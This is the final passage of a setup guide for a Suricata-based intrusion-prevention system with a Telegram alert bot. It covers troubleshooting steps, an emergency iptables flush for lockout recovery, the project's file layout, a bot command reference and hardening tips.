| No alerts in eve.json | Wrong interface | Verify interface name with `ip a` in `suricata.yaml` |
| Telegram alerts not sending | Wrong token/chat_id | Test with curl command in §8.3 |
| Bot not responding | Service not running | `sudo systemctl restart senitel-bot` |
| All traffic blocked | iptables misconfigured | `sudo iptables -F` to flush all rules (emergency) |
| Rules not loading | Syntax error in local.rules | `sudo suricata -T -c /etc/suricata/suricata.yaml` |
| High CPU usage | Too many rules | Disable low-priority rule sets in suricata-update |

### Emergency: Flush All iptables Rules
```bash
# If you accidentally lock yourself out:
sudo iptables -F
sudo iptables -P INPUT ACCEPT
sudo iptables -P OUTPUT ACCEPT
sudo iptables -P FORWARD ACCEPT
```

### Validate Suricata Config
```bash
sudo suricata -T -c /etc/suricata/suricata.yaml -v
```

### View Suricata Stats
```bash
sudo suricatasc -c uptime
sudo suricatasc -c iface-stat ens33
```

---

## 15. Project File Structure

```
/opt/senitel/
├── monitor.py           ← Alert monitor & auto-blocker
├── bot.py               ← Telegram command bot
├── blocked_ips.json     ← Persistent blocked IP store
├── monitor.log          ← Monitor script log
└── bot.log              ← Bot script log

/etc/suricata/
├── suricata.yaml        ← Main Suricata config
└── rules/
    ├── suricata.rules   ← Emerging Threats rules (auto-updated)
    └── local.rules      ← Senitel custom rules (26 rules)

/etc/systemd/system/
├── suricata.service            ← Suricata IPS engine
├── senitel-monitor.service     ← Senitel alert monitor
└── senitel-bot.service         ← Senitel Telegram bot

/etc/fail2ban/
├── filter.d/suricata.conf   ← Log parser for eve.json
└── jail.d/suricata.conf     ← Senitel jail config

/var/log/suricata/
└── eve.json             ← Live alert & event log
```

---

## 📱 Senitel Bot Commands Reference

| Command | Description |
|---|---|
| `/help` | Show all available commands |
| `/status` | Live status of all services |
| `/stats` | Alert counts and block summary |
| `/blocked` | List all currently blocked IPs |
| `/unban <ip>` | Unban a specific IP address |
| `/recent` | Show last 5 attack alerts |
| `/topattackers` | Show top 5 attacking source IPs |
| `/banlist` | Show fail2ban banned IPs |
| `/reload` | Reload Suricata detection rules |

---

## 🔐 Security Hardening Tips

- Change `BLOCK_THRESHOLD` to `3` for aggressive environments
- Rotate Telegram Bot Token every 90 days
- Store credentials in environment variables, not hardcoded in scripts
- Run `sudo suricata-update` weekly via cron:
  ```
  0 3 * * 0 root /usr/bin/suricata-update && systemctl reload suricata
  ```
- Regularly review `/opt/senitel/blocked_ips.json` to clean up false positives
- Add your Windows host IP to `WHITELIST_IPS` in `/opt/senitel/monitor.py` to avoid accidental lockout

---

*Generated: Senitel — Suricata IPS + Telegram Bot | Ubuntu VM on VMware*
